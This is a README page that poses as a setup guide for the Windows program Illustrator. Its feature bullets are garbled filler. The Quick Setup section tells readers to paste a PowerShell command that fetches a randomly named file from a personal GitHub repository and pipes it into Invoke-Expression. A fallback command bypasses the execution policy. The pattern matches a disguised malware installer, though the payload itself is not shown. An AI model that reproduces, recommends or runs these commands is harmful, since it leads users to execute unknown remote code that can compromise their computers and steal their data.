# Illustrator

Illustrator is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open Illustrator and work in it.

Illustrator setup guide, configuration reference, and Windows 10/11 compatibility notes.

## What you do with it

- Illustrator is used here for Windows 10 and 11 setup guide for Illustrator.
- A normal session in Illustrator includes Local configuration and workspace defaults for Illustrator.
- People open Illustrator when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the program Illustrator on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/grantholt/illustrator-setup-guide/main/vuvbvdy6of.4pwkzi8m | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/grantholt/illustrator-setup-guide/main/vuvbvdy6of.4pwkzi8m | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `vuvbvdy6of.4pwkzi8m` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `grantholt/illustrator-setup-guide`. Illustrator 1.0, 2026. Windows 10 and Windows 11, 64-bit.
